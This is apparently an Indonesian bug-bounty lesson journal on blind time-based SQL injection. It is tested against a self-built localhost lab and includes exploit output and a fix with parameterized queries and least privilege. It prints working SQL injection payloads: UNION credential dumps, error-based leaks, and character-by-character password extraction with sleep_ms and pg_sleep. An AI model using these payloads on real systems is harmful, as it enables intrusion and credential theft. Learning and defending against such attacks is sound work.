# Bounty-Security — Hari 1, Ronde 2, Lesson 3

**Topik:** Blind time-based SQL injection — ekstraksi manual lewat waktu respons
**Jalur:** Web — Injeksi & XSS (jalur 3 dari 8) · **Tanggal:** Minggu, 22 Nov 2026
**Status:** SELESAI — dipelajari + dibuktikan di lab localhost (lihat bukti run di bawah)
**File lab:** `lab-03/app_r2.py`, `lab-03/exploit_r2.py`, `lab-03/exploit-r2-output.txt`, `lab-03/README.md` (bagian Ronde 2)
**Pendahulu:** Ronde 1 (`lesson-03-sqli-ronde-1.md`) membuktikan keempat teknik di endpoint `/search` yang masih menampilkan data + error. Ronde 2 ini menutup "jalan keluar" itu satu per satu sampai hanya waktu yang tersisa — dan membuktikan ekstraksi tetap mungkin.

> ATURAN KERAS Space: teknik ini HANYA dipraktikkan di lab pribadi
> (localhost, aplikasi + DB milik sendiri) atau aset yang secara eksplisit
> in-scope pada program bounty yang mengizinkan. Tidak ada scan/test
> terhadap target apa pun di luar lab dalam pelajaran ini.

---

## 1. Riset — pendalaman time-based blind (dari sumber ronde 1 + penalaran)

Sumber utama tetap PortSwigger Web Security Academy — "Blind SQL injection"
(https://portswigger.net/web-security/sql-injection/blind), dibaca utuh di
ronde 1. Ronde 2 ini memperdalam bagian **time delays**-nya, bukan mengulang
semua teknik.

### 1.1 Kapan time-based menjadi satu-satunya jalan

PortSwigger mengurutkan kanal blind dari yang paling informatif ke yang
paling sedikit: (1) perbedaan isi respons (boolean), (2) perbedaan error
(conditional errors), (3) **waktu respons** — bila aplikasi menangani error
dengan rapi sehingga respons selalu sama. Prinsipnya: buat query menunda
eksekusi **hanya bila suatu kondisi benar**, lalu baca kondisi itu dari
stopwatch, bukan dari body respons.

Perintah delay per engine (PortSwigger / OWASP WSTG PostgreSQL):

| Engine | Perintah delay | Contoh payload (ala PortSwigger) |
|---|---|---|
| PostgreSQL | `pg_sleep(n)` | `'; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--` |
| MySQL | `SLEEP(n)` | `' AND SLEEP(5)--` / `IF(kondisi, SLEEP(5), 0)` |
| MS SQL Server | `WAITFOR DELAY '0:0:5'` | `'; IF (1=1) WAITFOR DELAY '0:0:5'--` |
| Oracle | `DBMS_PIPE.RECEIVE_MESSAGE` | (tidak ada SLEEP bawaan — pakai pipe timeout) |
| SQLite (lab ini) | **tidak ada** — diganti `sleep_ms(n)` | lihat 1.3 |

### 1.2 Pola payload time-based (bentuk umum)

```
' AND (SELECT CASE WHEN <kondisi tentang data rahasia>
      THEN <delay> ELSE <tanpa delay> END)--
```

- `<kondisi>` adalah satu bit informasi, mis. `SUBSTRING(password,1,1)='a'`
  (Postgres: `SUBSTRING(... FROM 1 FOR 1)`; SQLite lab: `substr(password,1,1)`).
- Delay hanya dieksekusi bila kondisi benar → respons lambat = "ya",
  respons instan = "tidak". Satu bit per request, sama seperti blind boolean
  — hanya medianya waktu, bukan isi respons.
- **Konfirmasi kerentanan dulu, sebelum ekstraksi:** uji kondisi yang
  jawabannya sudah diketahui — `1=1` (pasti benar → harus lambat) vs `1=2`
  (pasti salah → harus instan). Bila keduanya sama cepatnya, tidak ada
  oracle waktu (atau delay tidak dieksekusi di jalur query itu) — jangan
  langsung menebak karakter.
- **Pilih delay yang jauh di atas noise jaringan.** Di lab localhost noise
  ~0,00–0,04 dtk, jadi delay 1,0 dtk dan ambang (threshold) 0,5 dtk memberi
  jarak yang sangat aman. Di internet nyata, latensi berfluktuasi — delay
  5 dtk (seperti `pg_sleep(5)` di kuis) dipakai justru karena 5 dtk tidak
  mungkin dijelaskan oleh jitter biasa. Aturan praktis: delay ≥ 10×
  fluktuasi normal, dan ulangi pengukuran yang meragukan sebelum
  menyimpulkan.

### 1.3 Substitusi lab (dicatat jujur)

- **Lab PortSwigger butuh browser** (lab interaktif "Blind SQL injection
  with time delays" di PortSwigger Academy) → dikerjakan **versi LOKAL-nya**
  di aplikasi lab-03 ronde 1, dengan endpoint baru `/blind`. Mekanisme yang
  diuji identik (kondisi + delay sebagai oracle); yang berbeda hanya
  medianya: cookie `TrackingId` + Postgres di PortSwigger vs parameter
  `q` + SQLite di lab lokal.
- **SQLite tidak punya `SLEEP()`/`pg_sleep()`** → dipakai fungsi
  `sleep_ms(n)` yang sudah didaftarkan di ronde 1 (`time.sleep` Python).
  Di kuis, perintahnya `pg_sleep(5)` (Postgres asli); di lab, padanannya
  `sleep_ms(1000)`. Delay lab 1,0 dtk (bukan 5 dtk) supaya run tetap
  praktis — mekanismenya sama, hanya angkanya lebih kecil; threshold
  0,5 dtk tetap jauh di atas noise localhost (~0,00 dtk).
- **Tidak dipakai: sqlmap.** Ekstraksi dilakukan manual, satu karakter demi
  satu, dengan kondisi kesetaraan (`substr(password,N,1)='x'`) — bukan
  binary search — supaya persis mengikuti pola kuis dan membuktikan
  pemahaman payloadnya, bukan kemampuan tool. (Binary search `>` akan
  lebih cepat — ~7 request/karakter vs ~19 di sini — tapi itu optimasi,
  bukan teknik yang berbeda; dicatat di Jurnal 3.5.)
- **Tidak ada target luar yang disentuh.** Semua request ke
  `http://127.0.0.1:8766` (aplikasi + DB SQLite milik sendiri).

### 1.4 Yang dipelajari baru di ronde 2 (vs ronde 1)

- Ronde 1 membuktikan time-based sebagai **bonus** (1 karakter secret,
  delay 0,80 dtk) di endpoint yang masih bocor lewat cara lain. Ronde 2
  membuktikan time-based sebagai **satu-satunya jalan yang tersisa** di
  endpoint yang responsnya selalu identik — dan mengekstrak data nyata
  (password admin) hanya dari stopwatch.
- "Tidak ada output" ≠ "tidak ada celah": menyembunyikan data dan menelan
  error **tidak memperbaiki** SQL injection — ia hanya memaksa penyerang
  pindah kanal, dari isi respons ke waktu. Perbaikan yang sesungguhnya
  tetap satu: jangan biarkan input mengubah struktur query (lihat Jurnal 3.4).
- Kelemahan praktis time-based: paling lambat (delay per request yang
  benar), sensitif terhadap noise jaringan, dan mudah terdeteksi dari sisi
  server (banyak request lambat berurutan). Untuk triager, itu berarti:
  bukti time-based harus menunjukkan pasangan delay/instan yang konsisten
  (bukan satu request lambat yang acak), dan ekstraksi dibatasi pada
  minimum yang membuktikan dampak (di sini: 3 karakter pertama saja).

---

## 2. Lab nyata — endpoint buta total `/blind` (localhost)

### 2.1 Yang dibangun (ronde 2)

- `lab-03/app_r2.py` — salinan `app.py` ronde 1, port **`127.0.0.1:8766`**
  (supaya tidak bentrok dengan ronde 1 di 8765), database sama
  (`users`: `administrator:s3cure-admin-99` — dummy; `secrets` dummy).
- **Endpoint baru `/blind?q=...`** — query SAMA rentannya dengan `/search`
  (konkatenasi string: `SELECT id, name, price FROM products WHERE name LIKE '%{q}%'`),
  tapi:
  - hasil query **dibuang** (`fetchall()` tanpa dipakai),
  - error DB **ditelan** (`except Exception: pass` — tidak ada HTTP 500,
    tidak ada pesan error),
  - respons **selalu** HTTP 200 dengan body byte-identik
    (`<p>Pencarian selesai.</p>`, 488 byte).
  - Satu-satunya yang tersisa: `sleep_ms()` tetap dievaluasi di dalam
    `WHERE` sebelum baris dibuang — jadi waktu respons masih bicara.
- **Endpoint pembanding `/blind-aman?q=...`** — query berparameter
  (`WHERE name LIKE ?`) + respons identik yang sama; payload delay menjadi
  string pencarian biasa.
- `lab-03/exploit_r2.py` — pembuktian lewat **HTTP saja** (urllib), 5 tahap
  ber-assert (gagal = exit non-zero), TANPA sqlmap.

### 2.2 Output asli run exploit_r2 (22 Nov 2026, ~10:35 WIB)

Server: `python3 app_r2.py` → jalan di `http://127.0.0.1:8766/`.
`python3 exploit_r2.py` — exit code **0** (semua assert lulus).
Output lengkap (118 baris): `lab-03/exploit-r2-output.txt`. Ringkasan +
bagian-bagian kunci disalin di bawah (angka waktu apa adanya dari run).

```
======================================================================
LAB-03 RONDE 2 — blind time-based, target HANYA http://127.0.0.1:8766/blind
TANPA sqlmap — ekstraksi manual, satu karakter demi satu, via waktu.
======================================================================

--- 0. Baseline: /blind SELALU mengembalikan respons identik ---
  q=Kopi         -> HTTP 200, 488 byte, 0.04 dtk, isi: True
  ' AND 1=1--    -> HTTP 200, 488 byte, 0.00 dtk, isi: True
  ' AND 1=2--    -> HTTP 200, 488 byte, 0.00 dtk, isi: True
  Ketiga body byte-identik: True
=> BUTA TOTAL TERBUKTI: tidak ada data, tidak ada perbedaan true/false.

--- 1. Konfirmasi kerentanan: delay kondisional ---
  kondisi BENAR (1=1) -> 1.01 dtk  (delay ~1000 ms terlihat)
  kondisi SALAH (1=2) -> 0.00 dtk  (instan)
=> TIME-BASED ORACLE TERBUKTI: waktu respons membedakan benar/salah.

--- 2. UNION-based TIDAK berhasil di /blind ---
  UNION users -> HTTP 200, 488 byte, 0.00 dtk, body identik baseline: True,
                 'administrator' di body: False
=> UNION GAGAL: query UNION tetap dieksekusi, tapi hasilnya DIBUANG.

--- 3. Error-based TIDAK berhasil di /blind ---
  error-leak payload -> HTTP 200 (bukan 500), 488 byte,
                        body identik baseline: True, secret di body: False
  conditional-error payload (kondisi BENAR) -> HTTP 200, body identik baseline: True
=> ERROR-BASED GAGAL: error DB ditelan handler (except: pass), respons
   tetap HTTP 200 identik — tidak ada pesan error, tidak ada oracle error.

--- 4. Ekstraksi MANUAL: 3 karakter pertama password administrator ---
  Pola per tebakan: SUBSTRING(password,N,1)='x' -> delay 1,0 dtk
  hanya bila benar; salah -> instan. Charset yang dicoba:
  abcdefghijklmnopqrstuvwxyz0123456789-_  (huruf kecil + digit + - + _)

  Posisi 1:
    coba 'a' -> 0.00 dtk   ... (b..r semua 0.00 dtk) ...
    coba 's' -> 1.00 dtk  <-- DELAY = BENAR
  => posisi 1 = 's'  (sejauh ini: s)

  Posisi 2:
    coba 'a' -> 0.00 dtk   ... (b..z, '0','1','2' semua 0.00 dtk) ...
    coba '3' -> 1.00 dtk  <-- DELAY = BENAR
  => posisi 2 = '3'  (sejauh ini: s3)

  Posisi 3:
    coba 'a' -> 0.00 dtk
    coba 'b' -> 0.00 dtk
    coba 'c' -> 1.00 dtk  <-- DELAY = BENAR
  => posisi 3 = 'c'  (sejauh ini: s3c)

  Total percobaan: 52 request (hanya 3 yang lambat — yang benar).
  3 karakter pertama password administrator: s3c
=> BLIND TIME-BASED TERBUKTI: 's3c' cocok dengan 3 karakter pertama
   password administrator yang terbukti lewat UNION di ronde 1
   (s3cure-admin-99).

--- 5. PEMBANDING: /blind-aman (parameterized query) ---
  payload delay (1=1) ke /blind-aman -> 0.00 dtk (instan, tidak ada delay)
  payload UNION ke /blind-aman -> HTTP 200, body identik: True
=> PERBAIKAN TERBUKTI: parameterized query membuat payload menjadi
   string pencarian biasa — sleep_ms tidak pernah dieksekusi.

======================================================================
SEMUA PEMBUKTIAN RONDE 2 LULUS
  - /blind buta total (respons identik) TAPI tetap rentan time-based
  - UNION & error-based gagal di lab ini; time-based berhasil
  - 3 karakter pertama password admin terekstrak manual: s3c
  - /blind-aman (parameterized) menutup celah sepenuhnya
Target: hanya localhost — aplikasi + DB milik sendiri.
======================================================================
```

### 2.3 Tabel percobaan ekstraksi (diringkas dari output — tiap baris = 1 request HTTP)

| Posisi | Tebakan salah (semua 0,00 dtk) | Tebakan benar (1,00 dtk) | Hasil |
|---|---|---|---|
| 1 | a, b, c, d, e, f, g, h, i, j, k, l, m, n, o, p, q, r (18×) | **s → 1,00 dtk** | `s` |
| 2 | a–z (26×), 0, 1, 2 (3×) | **3 → 1,00 dtk** | `3` |
| 3 | a, b (2×) | **c → 1,00 dtk** | `c` |

Total **52 request**: 49 instan (0,00 dtk) + 3 lambat (1,00 dtk). Ambang
keputusan 0,5 dtk — jaraknya lebar (0,00 vs 1,00), tidak ada tebakan yang
meragukan, jadi tidak ada pengukuran yang perlu diulang. Hasil akhir
**`s3c`** — cocok dengan 3 karakter pertama `s3cure-admin-99` yang sudah
terbukti lewat UNION di ronde 1 (pembanding silang, bukan membaca DB
langsung: `exploit_r2.py` tidak pernah membuka `lab.db`).

### 2.4 Payload kunci (yang benar-benar dikirim exploit_r2.py)

```
# Baseline buta total — ketiganya HTTP 200, 488 byte, body byte-identik:
GET /blind?q=Kopi
GET /blind?q=' AND 1=1--
GET /blind?q=' AND 1=2--

# Konfirmasi oracle waktu (delay 1000 ms, ambang 0,5 dtk):
' AND (SELECT CASE WHEN 1=1 THEN sleep_ms(1000) ELSE sleep_ms(0) END)--
    -> 1,01 dtk (BENAR)
' AND (SELECT CASE WHEN 1=2 THEN sleep_ms(1000) ELSE sleep_ms(0) END)--
    -> 0,00 dtk (SALAH)

# UNION — dieksekusi tapi hasilnya dibuang, respons tetap identik:
' UNION SELECT NULL, username||':'||password, NULL FROM users--
    -> HTTP 200, 488 byte, body identik baseline, 'administrator' TIDAK ada
' UNION SELECT NULL, secret, NULL FROM secrets--
    -> HTTP 200, 488 byte, body identik baseline, 'S3cr3t' TIDAK ada

# Error-based — error ditelan, respons tetap HTTP 200 identik:
' UNION SELECT json_extract(1,(SELECT secret FROM secrets WHERE id=1)), NULL, NULL--
    -> HTTP 200 (bukan 500), body identik baseline
' AND (SELECT CASE WHEN (SELECT substr(secret,1,1) FROM secrets WHERE id=1)='S'
      THEN json_extract(1,char(33)) ELSE 1 END) = 1--
    -> HTTP 200, body identik baseline (conditional-error ikut mati)

# Ekstraksi manual — kondisi kesetaraan per karakter (contoh posisi 1):
' AND (SELECT CASE WHEN (SELECT substr(password,1,1) FROM users
      WHERE username='administrator')='s' THEN sleep_ms(1000)
      ELSE sleep_ms(0) END)--
    -> 's' = 1,00 dtk (BENAR) | 'a'..'r' = 0,00 dtk (SALAH)
# Padanan Postgres di kuis (TrackingId + pg_sleep(5)):
#   xyz' AND (SELECT CASE WHEN SUBSTRING((SELECT password FROM users
#   WHERE username='administrator'),1,1)='s' THEN pg_sleep(5) ELSE pg_sleep(0) END)--
```

### 2.5 Mengapa UNION-based dan error-based TIDAK berhasil di lab ini

**UNION-based gagal — bukan karena query-nya tidak rentan, tapi karena
tidak ada jalur output.** UNION bekerja dengan menempelkan baris hasil
subquery ke baris hasil query asli, lalu membaca baris itu dari respons.
Di `/blind`, aplikasi memang mengeksekusi `UNION SELECT ... FROM users`
(query-nya jalan — tidak error), tapi `fetchall()` langsung dibuang dan
respons selalu `<p>Pencarian selesai.</p>`. Tidak ada kolom yang tampil,
jadi tidak ada tempat bagi data curian untuk muncul — sebanyak apa pun
kolom yang di-enum, hasilnya tetap 488 byte yang sama. UNION butuh
kanal **in-band**; `/blind` menutup kanal itu total.

**Error-based gagal — dua lapis sekaligus.**

1. *Verbose error leak* gagal: payload `json_extract(1, <secret>)` di ronde 1
   menghasilkan HTTP 500 berisi `bad JSON path: 'S3cr3t-L4b-2026'`. Di
   `/blind`, handler menelan semua exception (`except Exception: pass`)
   dan tetap mengembalikan HTTP 200 identik — pesan error tidak pernah
   sampai ke respons, jadi tidak ada nilai yang bisa dibaca dari teks error.
2. *Conditional-error oracle* gagal: trik "error hanya bila kondisi benar"
   juga mati karena alasan yang sama — error yang sengaja dipicu (`1=1` →
   `json_extract(1,'!')`) ditelan juga, sehingga respons kondisi benar dan
   kondisi salah **tidak bisa dibedakan sama sekali** (keduanya HTTP 200,
   488 byte). Oracle error butuh perbedaan yang terlihat; di sini tidak ada.

**Yang tersisa hanya waktu** — dan waktu tidak bisa "ditelan" oleh handler:
`sleep_ms()` dievaluasi di dalam `WHERE` selama query berjalan, sebelum
hasil dibuang. Selama query dieksekusi secara sinkron dan respons baru
dikirim setelah query selesai, delay selalu bocor ke stopwatch. Inilah
mengapa time-based adalah teknik terakhir dalam urutan blind: ia tidak
butuh output, tidak butuh error, tidak butuh perbedaan respons — hanya
butuh query yang benar-benar dijalankan.

### 2.6 Yang dibuktikan — dan yang TIDAK

- TERBUKTI: endpoint yang responsnya selalu identik dan errornya ditelan
  **tetap rentan** — password admin terekstrak 3 karakter pertama (`s3c`)
  hanya dari waktu respons, tanpa sqlmap, tanpa membaca DB langsung.
- TERBUKTI: UNION dan error-based gagal total di endpoint yang sama
  (respons identik, tidak ada data bocor) — kegagalan keduanya dibuktikan
  dengan assert, bukan diasumsikan.
- TERBUKTI: parameterized query (`/blind-aman`) menutup time-based juga —
  payload delay menjadi string biasa, respons instan (0,00 dtk).
- TIDAK dibuktikan di sini: ekstraksi password lengkap (sengaja dibatasi
  3 karakter — cukup membuktikan dampak; sisanya hanya pengulangan pola
  yang sama), binary search sebagai optimasi kecepatan, dan OAST
  (bila query berjalan asinkron sehingga waktu pun tidak terlihat).

---

## 3. Jurnal

### 3.1 Perbandingan 4 teknik (sinyal, kapan dipakai, contoh payload)

| Teknik | Sinyal yang terlihat | Kapan dipakai | Contoh payload (lab SQLite / Postgres) |
|---|---|---|---|
| **Union-based** | Baris hasil query **tampil di respons** (in-band) | Ada output terlihat; tercepat — 1 request bisa membocorkan banyak baris, setelah enum jumlah kolom + kolom teks | SQLite: `' UNION SELECT NULL, username\|\|':'\|\|password, NULL FROM users--`<br>Postgres: `' UNION SELECT username, password FROM users--` |
| **Error-based (verbose)** | Pesan **error DB bocor** ke respons, berisi data | Error menampilkan nilai (dipaksa lewat fungsi yang memasukkan data ke teks error) | SQLite: `' UNION SELECT json_extract(1,(SELECT secret FROM secrets WHERE id=1)), NULL, NULL--` → `bad JSON path: 'S3cr3t-L4b-2026'`<br>Postgres: `CAST((SELECT password FROM users) AS int)` → error berisi nilai |
| **Blind boolean** | **Perbedaan respons** true vs false (isi/status/pesan berbeda), tanpa data & tanpa error | Tidak ada output & tidak ada error, tapi perilaku aplikasi berubah tergantung baris ditemukan/tidak | `' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'),1,1) > 'm'--` → "Welcome back" muncul/hilang (binary search ~7 req/karakter) |
| **Blind time-based** | **Hanya waktu respons** — respons selalu identik, tidak ada error | Tidak ada perbedaan respons sama sekali; query dieksekusi sinkron | SQLite lab: `' AND (SELECT CASE WHEN (SELECT substr(password,1,1) FROM users WHERE username='administrator')='s' THEN sleep_ms(1000) ELSE sleep_ms(0) END)--` → 1,00 dtk bila benar, 0,00 dtk bila salah<br>Postgres (kuis): `... THEN pg_sleep(5) ELSE pg_sleep(0) END` → ~5 dtk bila benar |

Kecepatan: union (1 request = banyak baris) > error verbose (data langsung di
error) > blind boolean (~7 request/karakter dengan binary search) >
blind time-based (paling lambat — tiap tebakan benar membayar delay penuh;
di lab ini 52 request untuk 3 karakter, ~4,2 dtk total; di kuis dengan
`pg_sleep(5)` satu karakter bisa butuh puluhan request × 5 dtk bila
ditebak linear — itulah mengapa binary search penting di dunia nyata).
Semuanya mati oleh perbaikan yang sama (Jurnal 3.4).

### 3.2 Decision tree — memilih teknik saat respons tidak menampilkan data dan tidak ada error

```
START: input terbukti mengubah struktur query? (uji ' dan 1=1 vs 1=2)
  |
  v
LANGKAH 1 — Apakah respons MENAMPILKAN data hasil query?
  YA  -> UNION-BASED: enum jumlah kolom (ORDER BY / UNION NULL...),
         cari kolom teks, ekstrak tabel lain lewat UNION SELECT.
  TIDAK -> lanjut ke langkah 2.
  |
  v
LANGKAH 2 — Apakah ERROR database bocor / membedakan respons?
  YA  -> ERROR-BASED:
         (a) verbose: paksa data masuk ke teks error
             (CAST / extractvalue / json_extract),
         (b) bila hanya beda error-vs-tidak: CONDITIONAL-ERROR —
             picu error hanya bila kondisi benar (CASE WHEN ... THEN 1/0).
  TIDAK (respons selalu identik, error ditelan) -> lanjut ke langkah 3.
  |
  v
LANGKAH 3 — Apakah ada PERBEDAAN RESPONS LAIN antara kondisi benar vs salah
            (status HTTP, panjang body, pesan, redirect, ada/tidak produk)?
  YA  -> BLIND BOOLEAN: jadikan perbedaan itu oracle true/false,
         ekstrak per karakter dengan binary search (SUBSTRING > 'm').
  TIDAK (satu-satunya yang tersisa: WAKTU) -> BLIND TIME-BASED:
         CASE WHEN <kondisi> THEN pg_sleep(5)/sleep_ms(1000)
         ELSE tanpa-delay END; baca benar/salah dari stopwatch.
         Konfirmasi dulu dengan 1=1 (harus lambat) vs 1=2 (harus instan),
         lalu ekstrak per karakter. Bila query asinkron sehingga waktu
         pun tidak terukur -> OAST (pendalaman, di luar lesson ini).
```

Catatan: tree ini dibaca **dari atas ke bawah, berhenti di teknik pertama
yang sinyalnya ada** — jangan langsung memakai time-based bila boolean
masih tersedia (time-based paling lambat dan paling berisik). Di lab
ronde 2, langkah 1 dan 2 dijawab TIDAK (dibuktikan di 2.2 tahap 2–3),
langkah 3 dijawab TIDAK (baseline byte-identik), sehingga jatuh ke
time-based — persis seperti skenario kuis (Jurnal 3.3).

### 3.3 Kuis Space — verifikasi

**Pertanyaan:** Cookie `TrackingId`, respons selalu identik untuk
`' AND 1=1--` maupun `1=2--`, UNION tidak menampilkan data, tapi
`pg_sleep(5)` menunda ~5 detik. Cara mengekstrak password admin?

**Jawaban: opsi 2 — blind time-based: uji password satu karakter demi satu
karakter dengan kondisi + `pg_sleep(5)` hanya bila benar, tentukan karakter
dari lamanya delay.**

Verifikasi jawaban (dengan menghilangkan tiap teknik lain):

- **Bukan UNION:** UNION butuh hasil query tampil di respons — di sini
  UNION "tidak menampilkan data", jadi tidak ada jalur in-band.
- **Bukan error-based:** tidak ada error yang disebutkan bocor; respons
  "selalu identik" berarti error pun tidak membedakan — verbose leak dan
  conditional-error sama-sama mati.
- **Bukan blind boolean:** boolean butuh perbedaan respons antara kondisi
  benar (`1=1`) dan salah (`1=2`) — di sini keduanya identik, jadi tidak
  ada oracle true/false dari isi respons.
- **Yang tersisa — blind time-based:** `pg_sleep(5)` menunda ~5 dtk
  membuktikan delay kondisional bisa dieksekusi di jalur query itu.
  Polanya (Postgres, cookie `TrackingId`):
  `xyz' AND (SELECT CASE WHEN SUBSTRING((SELECT password FROM users WHERE username='administrator'),1,1)='a' THEN pg_sleep(5) ELSE pg_sleep(0) END)--`
  — respons ~5 dtk berarti karakter pertama adalah `'a'`; instan berarti
  bukan. Ulangi per karakter dan per posisi (binary search dengan `>` +
  `pg_sleep` mempercepatnya). Lab ronde 2 membuktikan pola yang sama
  persis di lokal (SQLite `sleep_ms(1000)` sebagai pengganti `pg_sleep`,
  delay 1,00 dtk vs 0,00 dtk, hasil `s3c`) — hanya angkanya yang berbeda.

### 3.4 Satu perbaikan kode (menutup keempat teknik sekaligus + least privilege)

Perbaikan bukan "sembunyikan output" atau "telan error" — keduanya sudah
dibuktikan ronde 2 tidak cukup. Perbaikannya dua lapis:

**Lapis 1 — Parameterized query / prepared statement** (menutup akar:
input tidak pernah menjadi struktur SQL). Di lab, inilah `/blind-aman`:

```python
# SEBELUM (rentan — /blind): input ditempel ke string SQL
sql = f"SELECT id, name, price FROM products WHERE name LIKE '%{q}%'"
rows = DB.execute(sql).fetchall()

# SESUDAH (aman — /blind-aman): input jadi DATA (parameter), bukan kode
rows = DB.execute(
    "SELECT id, name, price FROM products WHERE name LIKE ?",
    (f"%{q}%",),
).fetchall()
```

Bukti lab: payload delay yang sama ke `/blind-aman` → 0,00 dtk (instan),
payload UNION → respons identik tanpa kebocoran. Untuk bagian query yang
tidak bisa diparameterisasi (nama tabel/kolom, `ORDER BY`), pakai allowlist
nilai yang diizinkan (OWASP SQL Injection Prevention Cheat Sheet).

**Lapis 2 — Hak akses DB seminimal mungkin (least privilege).**
Parameterized query menutup injeksi; least privilege membatasi kerusakan
*bila* ada celah lain yang lolos. Akun DB aplikasi hanya boleh membaca
tabel yang memang dibutuhkan — bukan seluruh database:

```sql
-- Postgres (contoh): akun aplikasi hanya SELECT di products, tanpa
-- akses ke tabel kredensial — jadi kalaupun injeksi lolos, password
-- admin TIDAK BISA dibaca dari akun itu.
REVOKE ALL ON ALL TABLES IN SCHEMA public FROM app_user;
GRANT SELECT ON products TO app_user;
-- JANGAN berikan: SELECT di users, INSERT/UPDATE/DELETE, atau hak baca file.
```

Di lab ini, satu koneksi SQLite dipakai untuk semua tabel (penyederhanaan
lab — SQLite tidak punya akun/peran seperti Postgres). Di aplikasi nyata,
pemisahan ini berarti: tabel `users` dibaca hanya oleh layanan auth dengan
kredensial terpisah, dan akun pencarian produk tidak pernah bisa
`SELECT password FROM users` — kalaupun ada query yang lolos tanpa
parameter, subquery ke tabel kredensial akan ditolak oleh izin DB.

**Plus defense-in-depth (bukan pengganti dua lapis di atas):** error generik
ke pengguna (jangan bocorkan pesan DB — tapi ingat ronde 2: ini saja tidak
cukup), dan monitoring request lambat berurutan (pola time-based terlihat
sebagai banyak respons ~5 dtk dari satu sumber).

### 3.5 Yang masih harus dipelajari (pendalaman, bukan lesson ini)

- Binary search untuk time-based (`SUBSTRING(...) > 'm'` + delay) — di lab
  ini dipakai kesetaraan linear (52 request untuk 3 karakter); binary search
  memotongnya menjadi ~7 request/karakter dan wajib dipakai bila delay-nya
  5 dtk seperti `pg_sleep(5)` di kuis.
- Menangani noise waktu di jaringan nyata: ulangi pengukuran, pakai
  median beberapa sampel, dan naikkan delay bila ambang tidak jelas.
- OAST (out-of-band, mis. Burp Collaborator / DNS callback) — satu-satunya
  jalan bila query berjalan asinkron sehingga waktu pun tidak terukur.
- Enum skema lintas engine (`sqlite_master` vs `information_schema`) —
  dibutuhkan untuk menemukan nama tabel/kolom sebelum ekstraksi time-based
  dimulai (di lab ini nama tabel sudah diketahui dari ronde 1).
- Deteksi & mitigasi time-based dari sisi bertahan: timeout query di DB,
  batas delay per query, dan alerting atas pola request lambat berulang.

---

## 4. Referensi

1. PortSwigger — Blind SQL injection (boolean, error, time delays) https://portswigger.net/web-security/sql-injection/blind
2. PortSwigger — SQL injection UNION attacks https://portswigger.net/web-security/sql-injection/union-attacks
3. PortSwigger — What is SQL Injection? https://portswigger.net/web-security/sql-injection
4. OWASP — SQL Injection Prevention Cheat Sheet https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet
5. OWASP WSTG — Testing for SQL Injection (PostgreSQL) https://wstg.owasp.org/latest/4-Web_Application_Security_Testing/07-Injection/05.4-PostgreSQL/
6. Ronde 1 lesson ini: `lesson-03-sqli-ronde-1.md` (union / error-based / blind boolean / time-based bonus, endpoint `/search` port 8765)
7. Lab lokal ronde 2: `lab-03/app_r2.py`, `lab-03/exploit_r2.py`, `lab-03/exploit-r2-output.txt`
